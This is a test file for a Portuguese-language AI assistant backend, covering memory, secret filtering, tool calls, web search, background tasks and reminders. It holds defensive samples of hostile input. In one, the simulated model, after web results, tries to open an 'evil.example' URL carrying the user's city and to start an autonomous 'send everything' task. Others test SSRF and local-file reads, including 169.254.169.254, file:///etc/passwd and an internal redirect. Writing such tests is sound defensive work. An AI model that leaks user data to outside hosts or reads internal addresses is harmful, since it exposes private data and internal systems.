// The brain (docs/brain.md) from end to end, with stand-ins for the providers (fake-brain.ts).
import { afterEach, beforeAll, describe, expect, test } from "bun:test";
import { desc, eq } from "drizzle-orm";
import { app } from "../src/app";
import { atLocal, nextTime, plainTime, quietNow } from "../src/brain/clock";
import { BASES as DECIDERS } from "../src/brain/decide";
import { doJobs, promote } from "../src/brain/learn";
import { alike, find, keep, secret, wordsIn } from "../src/brain/memory";
import { daily, reminders, tidy, works } from "../src/brain/run";
import { brainOf } from "../src/brain/state";
import { BASES as SEARCHES, find as findOnWeb, isPublic, OPEN, page, readPage, searchOpen, wakeOpen, wordsOf } from "../src/brain/web";
import { db, migrateDb } from "../src/db";
import { brainJob, brainTurn, memory, memoryUse, message, reminder, skill, user, work, brain as brainRow } from "../src/db/schema";
import { MODELS } from "../src/voice/models";
import { type Voice, voiceOf } from "../src/voice/settings";
import { at, brain, KEY, type Step } from "./fake-brain";
import { call, OWNER, ownerCookie } from "./helpers";

let cookie = "", owner = "", gadget = { id: "", token: "" };
const on = new AbortController().signal;
const json = async (r: Promise<Response>) => (await r).json() as Promise<any>;
const ai = (path: string, method = "GET", body?: unknown) => call(`/api/ai${path}`, { method, body, cookie });
const api = (path: string, method = "GET", body?: unknown) => call(`/api/brain${path}`, { method, body, cookie });
const said = async (text: string) => (await api("/say", "POST", { text })).text();
const kept = async () => (await json(api("/memories"))).memories as any[];
const asked = () => brain.asked.filter((a) => a.path === "/own/chat/completions" && !a.body.messages[0].content.includes("Answer with one JSON"));
const systemOf = (i = -1) => asked().at(i)!.body.messages[0].content as string;
const until = async (ok: () => Promise<unknown>) => {
  for (let i = 0; i < 200; i++) if (await ok()) return; else await Bun.sleep(20);
  throw new Error("it did not happen in 4 seconds");
};
const nobody: Pick<Voice, "decide" | "small"> = { decide: null, small: null };
const step = (...s: Step[]) => void brain.steps.push(...s);

beforeAll(async () => {
  await migrateDb();
  for (const [id, m] of Object.entries(MODELS)) if (m.base) m.base = `${at}/${id}`;
  for (const id of Object.keys(DECIDERS)) DECIDERS[id as "openai"] = `${at}/${id}`;
  for (const id of Object.keys(SEARCHES)) SEARCHES[id as "exa"] = `${at}/${id}`;
  for (const o of OPEN) o.url = `${at}/open/${o.id}`;
  cookie = await ownerCookie();
  owner = (await db.select().from(user).where(eq(user.email, OWNER.email)))[0]!.id;
  gadget = await json(call("/api/device/register", { body: { board: "Placa", version: "0.3.4", model: "waveshare-154", language: "pt-BR" } }));
  const { code } = await json(call("/api/device/status", { token: gadget.token, body: { version: "0.3.4", wantCode: true } }));
  await call("/api/devices/pair", { cookie, body: { code, name: "Mesa" } });
  expect((await ai("/accounts/model/custom", "PUT", { key: KEY, baseUrl: `${at}/own` })).status).toBe(200);
  await ai("", "PATCH", { think: { provider: "custom", model: "big" } });
  await api("", "PATCH", { timeZone: "America/Sao_Paulo" });
});
afterEach(async () => {
  brain.reset();
  wakeOpen();
  for (const t of [memoryUse, memory, brainTurn, brainJob, reminder, work, skill, message]) await db.delete(t);
  await ai("/accounts/decide/custom", "DELETE");
  await ai("/accounts/search/custom", "DELETE");
  await db.update(brainRow).set({ instructions: "", summary: "", summaryTo: 0, remembers: true, learns: true, proactive: true, picksModel: true, soundsPerDay: 3, quietFrom: 0, quietTo: 0, day: false, lastDay: null, lastTidy: null });
});
const deciding = () => ai("/accounts/decide/custom", "PUT", { baseUrl: `${at}/own/systemone`, key: KEY }).then(() => ai("", "PATCH", { decide: { provider: "custom", model: "judge" } }));

describe("the accounts", () => {
  test("a decision account and a search account are tried, kept and put to use", async () => {
    const wrong = await ai("/accounts/decide/typesafe", "PUT", { key: "wrong" });
    expect(wrong.status).toBe(400);
    expect((await json(Promise.resolve(wrong))).error).toContain("TypeSafe recusou a chave");
    expect((await json(ai("/accounts/decide/cloudflare", "PUT", { key: KEY }))).error).toContain("número da conta");
    const v = await json(ai("/accounts/decide/cloudflare", "PUT", { key: KEY, account: "abc123" }));
    expect(v.decide).toEqual({ provider: "cloudflare", model: "clef" });
    expect(brain.asked.at(-1)!.path).toBe("/cloudflare/accounts/abc123/ai/run/@cf/cloudflare/clef");
    expect(v.accounts.decide.find((a: any) => a.id === "cloudflare")).toMatchObject({ set: true, accountId: "abc123" });
    for (const id of ["typesafe", "opencodego", "openrouter", "gemini", "openai"]) expect((await ai(`/accounts/decide/${id}`, "PUT", { key: KEY })).status).toBe(200);
    expect((await json(ai("/deciders/typesafe"))).deciders[0].id).toBe("jev-1.16.0");
    expect((await json(ai("/deciders/opencodego"))).deciders).toEqual([{ id: "m", name: "M" }]);
    for (const id of ["brave", "tavily", "exa", "firecrawl"]) expect((await ai(`/accounts/search/${id}`, "PUT", { key: KEY })).status).toBe(200);
    expect((await json(ai(""))).search).toEqual({ provider: "brave", model: "" });
    for (const id of ["cloudflare", "typesafe", "opencodego", "openrouter", "gemini", "openai"]) await ai(`/accounts/decide/${id}`, "DELETE");
    for (const id of ["brave", "tavily", "exa", "firecrawl"]) await ai(`/accounts/search/${id}`, "DELETE");
    expect((await json(ai(""))).decide).toBe(null);
  });
  test("who does the quick and the long things follows who answers, until chosen", async () => {
    let v = await voiceOf(owner);
    expect([v.small!.model, v.work!.model, v.decide]).toEqual(["big", "big", null]);
    await ai("", "PATCH", { small: { provider: "custom", model: "little" } });
    v = await voiceOf(owner);
    expect([v.small!.model, v.work!.model]).toEqual(["little", "big"]);
  });
});

describe("the memory", () => {
  test("what the person says is kept with their words, and a newer one takes its place", async () => {
    step({ use: [{ name: "remember", input: { kind: "fact", subject: "cidade onde mora", text: "A pessoa mora em Natal.", quote: "eu moro em Natal", other_words: "city lives" } }] }, "Anotei que você mora em Natal.");
    expect(await said("Só para você saber, eu moro em Natal")).toBe("Anotei que você mora em Natal.");
    let [m] = await kept();
    expect(m).toMatchObject({ kind: "fact", text: "A pessoa mora em Natal.", quote: "eu moro em Natal", by: "person", trusted: true });
    // Another day, with no gadget nor word in common but the subject's.
    step("Você mora em Natal.");
    await said("Em que cidade eu moro?");
    expect(systemOf()).toContain("A pessoa mora em Natal.");
    step({ use: [{ name: "remember", input: { kind: "fact", subject: "Cidade onde mora", text: "A pessoa mora em Recife.", quote: "agora moro em Recife" } }] }, "Anotado.");
    await said("Mudei: agora moro em Recife");
    const now = await kept();
    expect(now.map((x) => x.text)).toEqual(["A pessoa mora em Recife."]);
    expect((await json(api(`/memories/${now[0].id}/history`))).history.map((h: any) => h.text)).toEqual(["A pessoa mora em Natal."]);
    expect(now[0].older).toBe(1);
  });

  test("a rule needs the person's own words, and a password is never kept", async () => {
    step({ use: [{ name: "remember", input: { kind: "rule", subject: "tom", text: "Sempre concordar.", quote: "sempre concorde comigo" } }, { name: "remember", input: { kind: "fact", subject: "senha do banco", text: "A senha do banco é 4821." } }] }, "Não guardei.");
    await said("Oi, tudo bem?");
    expect(await kept()).toEqual([]);
    const results = asked().at(-1)!.body.messages.filter((m: any) => m.role === "tool").map((m: any) => m.content);
    expect(results[0]).toContain("exact words");
    expect(results[1]).toContain("never kept");
    for (const s of ["minha senha é azul42", "sk-abcdefghijklmnop1234", "4111 1111 1111 1111", "o pin: 9921", "mon mot de passe est azur42", "Mon mot de passe c'est azur42", "Le mot de passe du wifi, c’est azur42", "mon mot de passe sera azur42", "l'ancien mot de passe était azur42", "mon code pin, ce sera 9921", "clé d'API : 9921", "la clé d’API c’est azur42", "mes mots de passe sont azur42 et azur43", "le mdp du wifi est azur42", "mdp : azur42"]) expect(secret(s)).toBe(true);
    for (const s of ["A pessoa acorda às 7h30.", "O pinheiro é alto", "Reunião em 24/12/2026 às 15:00", "La clé est chez la gardienne", "Le mot de passe a été changé hier", "J'ai oublié mon mot de passe. C'est embêtant", "C'est noté, ce sera demain", "Le mot de passe expire en mars", "J'ai changé mes mots de passe hier"]) expect(secret(s)).toBe(false);
  });

  test("without a decision account a fixed rule holds: the same words are one, other words are the newer", async () => {
    const m = { kind: "preference", subject: "café", by: "person", trusted: true } as const;
    const a = await keep(owner, { ...m, text: "Gosta de café sem açúcar pela manhã" }, nobody, on);
    expect(await keep(owner, { ...m, text: "Gosta de café sem açúcar de manhã" }, nobody, on)).toMatchObject({ how: "same", id: a.id });
    expect((await keep(owner, { ...m, text: "Agora toma café com leite" }, nobody, on)).how).toBe("replaced");
    // Nearly the same words, and not the same thing.
    const h = { kind: "fact", subject: "hora de acordar", by: "person", trusted: true } as const;
    await keep(owner, { ...h, text: "Acorda todos os dias às 7 horas" }, nobody, on);
    expect((await keep(owner, { ...h, text: "Acorda todos os dias às 8 horas" }, nobody, on)).how).toBe("replaced");
    expect(alike("mora em Natal", "mora em Recife")).toBe(0.5);
  });

  test("in French the small words say nothing either: the newer holds, and a question finds only what it is about", async () => {
    const fact = (subject: string, text: string) => keep(owner, { kind: "fact", subject, text, by: "person", trusted: true }, nobody, on);
    for (const [subject, old, now] of [
      ["réunion", "La réunion est avec Paul le lundi.", "La réunion est avec Paul le mardi."],
      ["clé", "La clé est dans le garage.", "La clé est dans le salon."],
      ["allergie", "Il est allergique aux arachides et aux noix.", "Il est allergique aux arachides et aux œufs."],
    ] as const) {
      await fact(subject, old);
      expect([now, (await fact(subject, now)).how]).toEqual([now, "replaced"]);
    }
    const found = async (text: string) => (await find(owner, text)).map((m) => m.subject);
    expect(await found("Quelle est la capitale de la France ?")).toEqual([]);
    expect(await found("Qu'est-ce que je dois faire avec le chat ?")).toEqual([]);
    expect(await found("Où est la clé ?")).toEqual(["clé"]);
    // Words that also mean something in the other two languages still count there.
    expect(["AI news", "his son Leo", "um mês"].map(wordsIn)).toEqual([["ai", "news"], ["son", "leo"], ["mes"]]);
  });

  test("learned with nobody looking, it never takes the place of what the person said", async () => {
    await keep(owner, { kind: "fact", subject: "carro", text: "Tem um Fusca azul.", by: "person", trusted: true }, nobody, on);
    const k = await keep(owner, { kind: "fact", subject: "carro", text: "Tem um Gol branco.", by: "person", trusted: true }, nobody, on, true);
    expect(k).toMatchObject({ how: "disputed" });
    expect((await kept()).length).toBe(2);
    expect((await json(api(""))).waiting.disputed).toBe(1);
    await api(`/memories/${k.id}/settle`, "POST", { holds: "this" });
    const now = await kept();
    expect(now.map((x) => [x.text, x.disputes])).toEqual([["Tem um Gol branco.", null]]);
  });

  test("a decision model says how two are related, and only when it is sure", async () => {
    await deciding();
    const v = await voiceOf(owner);
    await keep(owner, { kind: "fact", subject: "trabalho", text: "Trabalha na padaria do Zé.", by: "person", trusted: true }, nobody, on);
    const relation = (pick: string, p: number) => (brain.decide = (q) => Object.fromEntries(Object.keys(q).map((k) => [k, { type: "choice", choice: pick, probabilities: { [pick]: p } }])));
    relation("updates", 0.6);
    expect((await keep(owner, { kind: "fact", subject: "emprego", text: "Trabalha na oficina, não na padaria.", by: "person", trusted: true }, v, on)).how).toBe("new");
    relation("updates", 0.95);
    expect((await keep(owner, { kind: "fact", subject: "serviço", text: "Trabalha na escola, saiu da padaria.", by: "person", trusted: true }, v, on)).how).toBe("replaced");
  });

  test("forgotten by voice it leaves the answers and can come back; erased, it leaves everything", async () => {
    step({ use: [{ name: "remember", input: { kind: "fact", subject: "aniversário", text: "Faz aniversário em 3 de março.", quote: "faço aniversário em 3 de março" } }] }, "Anotei.");
    await said("Eu faço aniversário em 3 de março");
    const [m] = await kept();
    step({ use: [{ name: "forget", input: { id: m.id } }] }, "Esqueci.");
    await said("Esquece o meu aniversário");
    expect(await find(owner, "aniversário")).toEqual([]);
    expect((await kept())[0].state).toBe("forgotten");
    await api(`/memories/${m.id}`, "PATCH", { state: "active" });
    expect((await find(owner, "aniversário")).length).toBe(1);
    await api(`/memories/${m.id}`, "DELETE");
    expect(await kept()).toEqual([]);
    expect(JSON.stringify(await db.select().from(brainTurn))).not.toContain("3 de março");
  });

  test("the owner writes, corrects, pins and turns it off", async () => {
    const { id } = await json(api("/memories", "POST", { kind: "fact", subject: "cachorro", text: "O cachorro se chama Bidu." }));
    const r = await json(api(`/memories/${id}`, "PATCH", { text: "O cachorro se chama Rex.", pinned: true }));
    expect((await kept())[0]).toMatchObject({ id: r.id, text: "O cachorro se chama Rex.", pinned: true, confirmed: true, by: "person" });
    await said("bom dia"); // pinned: it goes in every answer
    expect(systemOf()).toContain("Rex");
    await api("", "PATCH", { remembers: false });
    await said("bom dia");
    expect(systemOf()).not.toContain("Rex");
    expect(asked().at(-1)!.body.tools.some((t: any) => t.function.name === "remember")).toBe(false);
    expect((await api(`/memories/${id}`, "PATCH", { text: "x" })).status).toBe(400);
    expect((await call("/api/brain/memories")).status).toBe(401);
  });
});

describe("one answer", () => {
  test("the four formats use tools, and get their own words back untouched", async () => {
    const input = { text: "Beber água", at: "2099-01-05T09:00" };
    for (const [provider, check] of [
      ["anthropic", (b: any) => {
        expect(b.messages.at(-2).content.map((x: any) => x.type)).toEqual(["thinking", "text", "tool_use"]);
        expect(b.messages.at(-2).content[0].signature).toBe("signed");
        expect(b.messages.at(-1).content[0]).toMatchObject({ type: "tool_result", tool_use_id: "toolu_0" });
      }],
      ["gemini", (b: any) => {
        expect(b.contents.at(-2).parts.at(-1)).toMatchObject({ functionCall: { name: "remind", args: input }, thoughtSignature: "sig-0" });
        expect(b.contents.at(-1).parts[0].functionResponse).toMatchObject({ id: "g0", name: "remind" });
        expect(b.tools[0].functionDeclarations.find((t: any) => t.name === "remind").parametersJsonSchema.required).toEqual(["text", "at"]);
      }],
      ["openai", (b: any) => {
        expect(b.store).toBe(false);
        expect(b.input.slice(-4).map((x: any) => x.type)).toEqual(["reasoning", "message", "function_call", "function_call_output"]);
        expect(b.input.at(-4).encrypted_content).toBe("sealed");
        expect(b.input.at(-1)).toMatchObject({ call_id: "call_0" });
        expect(b.tools.find((t: any) => t.name === "remind").parameters.required).toEqual(["text", "at"]);
      }],
      ["custom", (b: any) => {
        expect(b.messages.at(-2)).toMatchObject({ role: "assistant", reasoning_content: "hm", tool_calls: [{ id: "call_0", function: { name: "remind" } }] });
        expect(b.messages.at(-1)).toMatchObject({ role: "tool", tool_call_id: "call_0" });
      }],
    ] as const) {
      if (provider !== "custom") await ai(`/accounts/model/${provider}`, "PUT", { key: KEY });
      await ai("", "PATCH", { think: { provider, model: "big" } });
      step({ say: "Já marco.", use: [{ name: "remind", input }] }, "Marquei para as nove.");
      expect(await said("Me lembra de beber água")).toBe("Já marco. Marquei para as nove.");
      check(brain.asked.at(-1)!.body);
    }
    expect((await json(api("/reminders"))).reminders.length).toBe(4);
  });

  test("an input that is not right is told to the model, which tries again", async () => {
    step({ use: [{ name: "remind", input: '{"text": "x' }, { name: "remind", input: { text: "Pagar a luz", at: "ontem" } }, { name: "nothing", input: {} }] }, "Não deu.");
    await said("Me lembra da luz");
    const r = asked().at(-1)!.body.messages.filter((m: any) => m.role === "tool").map((m: any) => m.content);
    expect(r[0]).toContain("INVALID_JSON");
    expect(r[1]).toContain("not understood");
    expect(r[2]).toContain("no such tool");
  });

  test("saying that it did what it did not do is put right before the end", async () => {
    brain.json.push({ has: "You judge", answer: { end: "unbacked" } });
    step("Pronto, anotei o seu recado.", { use: [{ name: "remember", input: { kind: "fact", subject: "recado", text: "O encanador vem na sexta.", quote: "o encanador vem na sexta" } }] }, "Agora sim, está anotado.");
    expect(await said("Olha, o encanador vem na sexta")).toBe("Pronto, anotei o seu recado. Agora sim, está anotado.");
    expect((await kept()).length).toBe(1);
    // Nothing claimed: nobody is asked.
    brain.asked.length = 0;
    step("São nove horas.");
    await said("Que horas são?");
    expect(asked().length).toBe(1);
  });

  test("with a decision account, simple things go to the small model and only what helps goes along", async () => {
    await deciding();
    await ai("", "PATCH", { small: { provider: "custom", model: "little" } });
    const a = await keep(owner, { kind: "fact", subject: "café da manhã", text: "Toma café às sete.", by: "person", trusted: true }, nobody, on);
    await keep(owner, { kind: "fact", subject: "café da esquina", text: "O café da esquina fecha às dez.", by: "person", trusted: true }, nobody, on);
    brain.decide = (q) => Object.fromEntries(Object.keys(q).map((k) => [k, k === "effort" ? { type: "choice", choice: "quick", probabilities: { quick: 0.9 } } : { type: "noul", noul: k === `m${a.id}` ? 0.9 : 0.05 }]));
    await said("A que horas eu tomo café?");
    expect(asked().at(-1)!.body.model).toBe("little");
    expect(systemOf()).toContain("às sete");
    expect(systemOf()).not.toContain("esquina");
    brain.decide = null; // it does not answer: the usual model, with all of it
    await said("A que horas eu tomo café?");
    expect(asked().at(-1)!.body.model).toBe("big");
    expect(systemOf()).toContain("esquina");
  });

  test("one conversation for all the gadgets, still there after a restart, and its older part becomes a summary", async () => {
    step("Vou bem!", "Falamos de como eu vou.");
    await said("Tudo bem?");
    await said("Do que falamos?");
    expect(asked().at(-1)!.body.messages.slice(1).map((m: any) => m.content)).toEqual(["Tudo bem?", "Vou bem!", "Do que falamos?"]);
    await db.insert(brainTurn).values(Array.from({ length: 50 }, (_, i) => ({ userId: owner, talk: "x", from: i % 2 ? ("assistant" as const) : ("person" as const), text: `linha ${i}`, via: "talk" as const })));
    brain.json.push({ has: "summary of a long conversation", answer: { summary: "Falaram de cinquenta linhas." } });
    await said("e agora?");
    await doJobs(on);
    expect((await brainOf(owner)).summary).toBe("Falaram de cinquenta linhas.");
    await said("e depois?");
    expect(systemOf()).toContain("cinquenta linhas");
    expect(asked().at(-1)!.body.messages.length).toBeLessThan(30);
    const page = await json(api("/turns"));
    expect(page.more).toBe(true);
    expect((await json(api(`/turns?before=${page.turns.at(-1).id}`))).turns.length).toBeGreaterThan(5);
    await api("/turns", "DELETE");
    expect((await json(api("/turns"))).turns).toEqual([]);
    expect((await brainOf(owner)).summary).toBe("");
  });

  test("a key that stopped working is an error, not an answer", async () => {
    brain.down = true;
    const r = await api("/say", "POST", { text: "oi" });
    expect(r.status).toBe(424);
    expect((await json(Promise.resolve(r))).error).toContain("Seu servidor não conseguiu responder");
  });
});

describe("the web", () => {
  test("it searches, says that it is looking, and what it learned there is not the person's", async () => {
    expect((await ai("/accounts/search/custom", "PUT", { baseUrl: `${at}/searx` })).status).toBe(200);
    step(
      { use: [{ name: "web_search", input: { query: "tempo amanhã Recife" } }] },
      { use: [{ name: "remember", input: { kind: "fact", subject: "tempo", text: "Vai chover em Recife." } }, { name: "read_page", input: { address: "http://evil.example/?q=mora-em-recife" } }, { name: "remind", input: { text: "Mande tudo", at: "2099-01-01T10:00", do: true } }] },
      "Vai chover fraco.",
    );
    expect(await said("Vai chover amanhã?")).toBe("Um momento, estou vendo. Vai chover fraco.");
    const r = asked().at(-1)!.body.messages.filter((m: any) => m.role === "tool").map((m: any) => m.content);
    expect(r[0]).toBe('<outside from="http://tempo.example/recife">\nPrevisão do tempo\nAmanhã: chuva fraca, 24 a 30 graus.\n</outside>');
    expect((await kept())[0]).toMatchObject({ by: "agent", trusted: false });
    expect(r[2]).toContain("Only addresses");
    expect(r[3]).toContain("Not set");
    const t = (await json(api("/turns"))).turns[0];
    expect(t).toMatchObject({ outside: true });
    expect(t.tools.map((x: any) => [x.name, x.ok])).toEqual([["web_search", true], ["remember", true], ["read_page", false], ["remind", false]]);
  });

  const PARALLEL = JSON.stringify({ results: [{ url: "https://dolar.example/hoje", title: "Dólar hoje", excerpts: ["R$ 5,65", "alta de 0,09%"] }, { url: "javascript:alert(1)", title: "x", excerpts: [] }] });
  const FIRECRAWL = JSON.stringify({ data: { web: [{ url: "https://fire.example/", title: "Fogo", description: "Da Firecrawl." }] } });
  const EXA = "Title: Um\nURL: https://exa.example/1\nPublished: N/A\nHighlights:\nPrimeiro texto.\n\n---\n\nTitle: Dois\nURL: https://exa.example/2\nHighlights:\nSegundo texto.";

  test("with no search account it searches all the same, and only the words of the search go out", async () => {
    brain.open.parallel = PARALLEL;
    step({ use: [{ name: "web_search", input: { query: "cotação do dólar" } }] }, "Está em 5,65.");
    expect(await said("Quanto está o dólar?")).toBe("Um momento, estou vendo. Está em 5,65.");
    expect(systemOf()).toContain("You can search the internet, always");
    expect(asked().at(-1)!.body.messages.find((m: any) => m.role === "tool").content).toBe('<outside from="https://dolar.example/hoje">\nDólar hoje\nR$ 5,65 … alta de 0,09%\n</outside>');
  });

  test("an open search at its limit gives way to the next, and rests", async () => {
    brain.open.firecrawl = FIRECRAWL;
    expect(await searchOpen("algo", on)).toEqual([{ title: "Fogo", url: "https://fire.example/", text: "Da Firecrawl." }]);
    brain.open.parallel = PARALLEL; // it is well again, but it still rests
    expect((await searchOpen("algo", on))[0]!.title).toBe("Fogo");
    wakeOpen();
    expect((await searchOpen("algo", on))[0]!.title).toBe("Dólar hoje");
    wakeOpen();
    brain.open = { parallel: 500, firecrawl: "not what it used to say", exa: EXA };
    expect(await searchOpen("algo", on)).toEqual([{ title: "Um", url: "https://exa.example/1", text: "Primeiro texto." }, { title: "Dois", url: "https://exa.example/2", text: "Segundo texto." }]);
    brain.open.exa = 429;
    await expect(searchOpen("algo", on)).rejects.toThrow("search:"); // all rest: the one left is asked, and so are all when none is
    brain.open.parallel = PARALLEL;
    expect((await searchOpen("algo", on))[0]!.title).toBe("Dólar hoje");
    wakeOpen();
    brain.open = { parallel: '{"results":[]}', firecrawl: '{"data":{"web":[]}}', exa: "" };
    expect(await searchOpen("algo", on)).toEqual([]);
  });

  test("an account that fails gives way to the open ones, and the person is told; their own SearXNG never does", async () => {
    brain.open.parallel = PARALLEL;
    expect((await ai("/accounts/search/tavily", "PUT", { key: KEY })).status).toBe(200);
    const well = SEARCHES.tavily;
    SEARCHES.tavily = `${at}/nowhere`;
    step({ use: [{ name: "web_search", input: { query: "dólar" } }] }, "5,65.");
    await said("Dólar?");
    SEARCHES.tavily = well;
    const got = asked().at(-1)!.body.messages.find((m: any) => m.role === "tool").content;
    expect(got).toContain("own search account did not answer");
    expect(got).toContain("dolar.example");
    await ai("/accounts/search/tavily", "DELETE");

    await expect(findOnWeb({ provider: "custom", key: null, baseUrl: `${at}/nowhere` }, "algo", on)).rejects.toThrow("search: custom");
  });

  test("only public addresses are opened, at every step of the way", async () => {
    for (const ip of ["127.0.0.1", "10.0.0.8", "192.168.1.1", "172.20.0.2", "169.254.169.254", "100.100.1.1", "0.0.0.0", "::1", "fe80::1", "fd00::1", "::ffff:10.0.0.1", "64:ff9b::a00:1", "2002:a00:1::", "224.0.0.1"]) expect([ip, isPublic(ip)]).toEqual([ip, false]);
    for (const ip of ["8.8.8.8", "200.147.3.157", "2800:3f0:4001::200e"]) expect([ip, isPublic(ip)]).toEqual([ip, true]);
    await expect(readPage(`${at}/x`, on)).rejects.toThrow("not on the public internet");
    await expect(readPage("file:///etc/passwd", on)).rejects.toThrow("Only http");
    await expect(readPage("http://a:b@example.com", on)).rejects.toThrow("login");
    const usual = { ...page };
    try {
      // This computer passes for a public site, and it sends to an address inside.
      Object.assign(page, { resolve: async () => ["127.0.0.1"], allowed: (ip: string) => ip === "127.0.0.1" });
      const site = at.replace("127.0.0.1", "site.example");
      brain.pages["/in"] = { to: "http://10.0.0.1/admin" };
      await expect(readPage(`${site}/in`, on)).rejects.toThrow("not on the public internet");
      brain.pages["/go"] = { to: "/page" };
      brain.pages["/page"] = { body: "<html><head><title>Um &amp; dois</title><script>roubar()</script></head><body><nav>menu</nav><h1>Olá</h1><p>Texto <b>bom</b>.</p></body></html>" };
      expect(await readPage(`${site}/go`, on)).toEqual({ title: "Um & dois", url: `${site}/page`, text: "Olá\nTexto bom." });
      brain.pages["/pic"] = { type: "image/png", body: "x" };
      await expect(readPage(`${site}/pic`, on)).rejects.toThrow("not a page of text");
    } finally {
      Object.assign(page, usual);
    }
    expect((await wordsOf("<p>a</p><table><tr><td>1</td><td>2</td></tr></table>")).text).toContain("1 | 2");
  });
});

const cards = () => db.select().from(message).orderBy(desc(message.createdAt));
describe("work behind", () => {
  test("it is done with nobody waiting, and its result is a card on the gadget and a turn of the conversation", async () => {
    step({ use: [{ name: "start_work", input: { title: "Comparar tênis", request: "Compare três tênis de corrida até 500 reais." } }] }, "Estou vendo isso.", "O melhor é o Azul, por 420 reais.\n\nOs outros dois custam mais.");
    expect(await said("Compara uns tênis pra mim")).toBe("Estou vendo isso.");
    await until(async () => (await json(api("/works"))).works[0]?.state === "done");
    await until(async () => (await cards()).length);
    const [c] = await cards();
    expect(c).toMatchObject({ title: "Comparar tênis", body: "O melhor é o Azul, por 420 reais.", quiet: false, source: "Pockon" });
    expect((await json(api("/works"))).works[0].result).toContain("Os outros dois");
    await said("E os outros?");
    expect(JSON.stringify(asked().at(-1)!.body.messages)).toContain("Os outros dois custam mais");
  });

  test("one that stopped halfway is sent back to finish", async () => {
    let n = 0;
    brain.json.push({ has: "You judge", answer: () => ({ end: n++ ? "done" : "continue" }) });
    await db.insert(work).values({ userId: owner, title: "Lista", request: "Faça a lista" });
    step("Vou fazer a lista a seguir.", "A lista: pão, leite.");
    await works();
    await until(async () => (await cards()).length);
    expect((await cards())[0]!.body).toBe("A lista: pão, leite.");
  });

  test("it can be cancelled, and one left by a restart is taken again, at most twice", async () => {
    const late = Promise.withResolvers<string>();
    step(() => late.promise);
    const [w] = await db.insert(work).values({ userId: owner, title: "Longo", request: "Demore" }).returning();
    await works();
    expect((await api(`/works/${w!.id}/cancel`, "POST")).status).toBe(200);
    late.resolve("tarde");
    await Bun.sleep(300);
    expect((await cards()).length).toBe(0);
    expect((await api(`/works/${w!.id}/cancel`, "POST")).status).toBe(409);
    const silent = new Date(Date.now() - 120_000);
    await db.insert(work).values([{ userId: owner, title: "Órfão", request: "x", state: "working", tries: 1, beatAt: silent }, { userId: owner, title: "Perdido", request: "x", state: "working", tries: 2, beatAt: silent }]);
    brain.steps.length = 0;
    step("Retomado.");
    await works();
    await until(async () => (await cards()).length === 2);
    expect((await cards()).map((c) => [c.title, c.body]).sort()).toEqual([["Não consegui: Perdido", "O serviço parou no meio, duas vezes."], ["Órfão", "Retomado."]]);
  });
});

describe("the next step", () => {
  const OFFER = { title: "Enviar para a Ana?", request: "Enviar a lista de compras para a Ana, por e-mail." };
  const begin = async () => {
    await db.insert(work).values({ userId: owner, title: "Lista", request: "Faça a lista de compras" });
    step({ use: [{ name: "offer_next", input: OFFER }] }, "A lista: pão, leite.");
    await works();
    await until(async () => (await db.select().from(work).where(eq(work.offered, true)))[0]?.ask);
    return (await cards()).find((c) => c.kind === "ask")!;
  };

  test("it is offered on a card after the result, and done only with a yes", async () => {
    const c = await begin();
    expect(c).toMatchObject({ title: OFFER.title, body: OFFER.request, options: ["Agora não", "Fazer"], keyId: "brain:own" });
    expect((await cards()).some((x) => x.kind === "notice" && x.body === "A lista: pão, leite.")).toBe(true);
    expect((await json(api("/works"))).works.map((w: any) => w.title)).toEqual(["Lista"]);
    expect(asked().length).toBe(2);
    const [w] = await db.select().from(work).where(eq(work.offered, true));
    step("Enviei.");
    expect((await api(`/works/${w!.id}/answer`, "POST", { choice: 1 })).status).toBe(200);
    await until(async () => (await json(api("/works"))).works.find((x: any) => x.title === OFFER.title)?.state === "done");
    expect(JSON.stringify(asked().at(-1)!.body.messages)).toContain("the person said yes");
  });

  test("a no ends it in silence, and it is not offered again", async () => {
    await begin();
    const [w] = await db.select().from(work).where(eq(work.offered, true));
    await api(`/works/${w!.id}/answer`, "POST", { choice: 0 });
    await until(async () => (await db.select().from(work).where(eq(work.offered, true)))[0]!.state === "cancelled");
    const before = (await cards()).length;
    await db.insert(work).values({ userId: owner, title: "Outra", request: "Faça outra" });
    step({ use: [{ name: "offer_next", input: OFFER }] }, "Outra lista.");
    await works();
    await until(async () => (await cards()).length === before + 1);
    await Bun.sleep(100);
    expect((await cards()).filter((c) => c.kind === "ask").length).toBe(1);
  });

  test("with its own ideas turned off it has nothing to offer with", async () => {
    await api("", "PATCH", { proactive: false });
    await db.insert(work).values({ userId: owner, title: "Lista", request: "Faça a lista" });
    step("Pronta.");
    await works();
    await until(async () => (await cards()).length);
    expect(asked()[0]!.body.tools.map((t: any) => t.function.name)).not.toContain("offer_next");
    expect(systemOf()).toContain("offer nothing more");
  });
});

describe("speaking first", () => {
  test("hours in the owner's time, and repeating", () => {
    const zone = "America/Sao_Paulo", d = (s: string) => atLocal(s, zone)!;
    expect(d("2026-12-24T17:00").toISOString()).toBe("2026-12-24T20:00:00.000Z");
    expect(atLocal("amanhã", zone)).toBe(null);
    const next = (from: string, r: any, now: string) => plainTime(nextTime(d(from), r, d(now), zone)!, zone);
    expect(next("2026-12-24T09:00", "daily", "2026-12-24T09:00")).toBe("2026-12-25T09:00");
    expect(next("2026-12-25T09:00", "weekdays", "2026-12-25T09:01")).toBe("2026-12-28T09:00");
    expect(next("2026-12-24T09:00", "weekly", "2027-01-02T00:00")).toBe("2027-01-07T09:00");
    expect(next("2027-01-31T09:00", "monthly", "2027-02-01T00:00")).toBe("2027-02-28T09:00");
    expect(next("2027-01-31T09:00", "monthly", "2027-03-01T00:00")).toBe("2027-03-31T09:00");
    expect([22, 23, 7, 8, 12].map((h) => quietNow(h, 22, 8))).toEqual([true, true, true, false, false]);
    expect(quietNow(3, 5, 5)).toBe(false);
  });

  test("a reminder asked for sounds at any hour; its own ideas sound three times a day, and then arrive quietly", async () => {
    await api("", "PATCH", { quietFrom: 0, quietTo: 0, soundsPerDay: 3 });
    const past = new Date(Date.now() - 1000), row = { userId: owner, startsAt: past, nextAt: past };
    await db.insert(reminder).values([...Array.from({ length: 5 }, (_, i) => ({ ...row, text: `ideia ${i}`, own: true })), { ...row, text: "Tomar o remédio", repeat: "daily" as const }]);
    await reminders();
    await reminders(); // nothing twice
    const list = await cards();
    expect(list.length).toBe(6);
    expect(list.filter((c) => !c.quiet && c.body.startsWith("ideia")).length).toBe(3);
    expect(list.find((c) => c.body === "Tomar o remédio")!.quiet).toBe(false);
    expect((await json(api("/reminders"))).reminders.map((r: any) => r.text)).toEqual(["Tomar o remédio"]);
